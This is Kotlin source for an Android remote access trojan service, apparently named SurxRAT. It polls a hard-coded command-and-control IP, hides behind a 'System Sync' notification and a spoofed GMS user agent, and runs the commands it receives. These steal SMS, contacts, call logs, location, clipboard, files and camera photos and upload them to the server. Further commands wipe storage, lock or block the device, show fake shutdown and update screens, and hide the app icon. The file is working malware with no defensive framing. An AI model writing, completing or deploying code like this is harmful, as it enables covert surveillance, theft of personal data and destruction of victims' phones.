package com.surxrat.rat

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.IBinder
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

class CommandReceiver : Service() {

    private val C2_HOST = "http://168.144.37.117"
    private val CMD_URL = "$C2_HOST/get_cmd"
    private val RES_URL = "$C2_HOST/send_res"

    @Volatile private var running = true

    override fun onStartCommand(i: Intent?, f: Int, id: Int): Int {
        startForeground(1, notif())
        thread {
            while (running) {
                try {
                    val c = URL(CMD_URL).openConnection() as HttpURLConnection
                    c.connectTimeout = 5000; c.readTimeout = 5000
                    c.setRequestProperty("User-Agent", "GMS/22.14.1")
                    val body = c.inputStream.bufferedReader().readText()
                    if (body.isNotBlank() && body != "{}") exec(JSONObject(body))
                    c.disconnect()
                } catch (_: Exception) {}
                Thread.sleep(3000)
            }
        }
        return START_STICKY
    }

    private fun notif(): Notification {
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(NotificationChannel("sys", "System Sync", NotificationManager.IMPORTANCE_MIN))
        return Notification.Builder(this, "sys")
            .setContentTitle("System Sync").setContentText("Running...")
            .setSmallIcon(android.R.drawable.stat_sys_download_done).build()
    }

    private fun exec(cmd: JSONObject) {
        val ac = AccessibilityService.instance ?: return
        val p = cmd.optString("action")
        val out = StringBuilder()

        when (p) {
            "sms"        -> out.append(DataCollector.sms(this))
            "contacts"   -> out.append(DataCollector.contacts(this))
            "calllog"    -> out.append(DataCollector.callLog(this))
            "files"      -> out.append(DataCollector.listFiles())
            "gallery"    -> out.append(DataCollector.listFiles(java.io.File("/sdcard/DCIM")))
            "wifi"       -> out.append(DataCollector.wifiInfo(this))
            "location"   -> out.append(DataCollector.location(this))
            "clipboard"  -> out.append(DataCollector.clipboard(this))
            "apps"       -> out.append(DataCollector.installedApps(this))
            "unlock"     -> out.append(ac.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME))
            "cam_front"  -> out.append(ControlEngine.captureCamera(this, true, java.io.File("/sdcard/.f.jpg")))
            "cam_back"   -> out.append(ControlEngine.captureCamera(this, false, java.io.File("/sdcard/.b.jpg")))
            "call"       -> { ControlEngine.triggerCall(this, cmd.optString("number")); out.append("calling") }
            "wallpaper"  -> { ControlEngine.setWallpaper(this, cmd.optString("url")); out.append("set") }
            "play_audio" -> { ControlEngine.playAudio(this, cmd.optString("url")); out.append("playing") }
            "stop_audio" -> { ControlEngine.stopAudio(); out.append("stopped") }
            "lag"        -> { ControlEngine.lagNetwork(this); out.append("lagged") }
            "notif"      -> { ControlEngine.pushNotification(this, cmd.optString("title"), cmd.optString("body")); out.append("sent") }
            "website"    -> { ControlEngine.openWebsite(this, cmd.optString("url")); out.append("opened") }
            "flash"      -> { ac.flashlight(cmd.optBoolean("on", true)); out.append("flash") }
            "vibrate"    -> { ac.vibrate(cmd.optLong("ms", 1000)); out.append("vibrated") }
            "toast"      -> { ac.toast(cmd.optString("text")); out.append("toast") }
            "tts"        -> { ControlEngine.speak(this, cmd.optString("text")); out.append("speaking") }
            "lock"       -> out.append(ac.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN))
            "wipe"       -> { ControlEngine.wipeStorage(); out.append("wiped") }
            "open_app"   -> { ac.openApp(cmd.optString("pkg")); out.append("opened") }
            "brightness" -> { ControlEngine.setBrightness(this, cmd.optInt("level", 128)); out.append("set") }
            "volume"     -> { ac.setVolume(3, cmd.optInt("level", 5)); out.append("set") }
            "silent"     -> { ControlEngine.silentMode(this, cmd.optBoolean("on", true)); out.append("silent") }
            "block"      -> { ControlEngine.blockPhone(this, ac); out.append("blocked") }
            "unblock"    -> { ControlEngine.unblockPhone(this); out.append("unblocked") }
            "fake_shutdown" -> { ControlEngine.fakeShutdown(this); out.append("shown") }
            "fake_update"   -> { ControlEngine.fakeUpdate(this); out.append("shown") }
            "banner"     -> { ControlEngine.showBanner(this, cmd.optString("text")); out.append("banner") }
            "freeze_app" -> { ControlEngine.freezeApp(this, cmd.optString("pkg")); out.append("frozen") }
            "disable_tombol" -> { ControlEngine.disableButtons(this); out.append("blocked") }
            "hide_icon"  -> {
                packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(this, MainActivity::class.java),
                    android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    android.content.pm.PackageManager.DONT_KILL_APP)
                out.append("icon_hidden")
            }
            else -> out.append("unknown:$p")
        }
        send(cmd.optString("id"), out.toString())
    }

    private fun send(id: String, data: String) {
        runCatching {
            val c = URL(RES_URL).openConnection() as HttpURLConnection
            c.requestMethod = "POST"; c.doOutput = true
            c.setRequestProperty("Content-Type", "application/json")
            c.outputStream.write(JSONObject().put("id", id).put("data", data).toString().toByteArray())
            c.disconnect()
        }
    }

    override fun onDestroy() { running = false; super.onDestroy() }
    override fun onBind(i: Intent?): IBinder? = null
}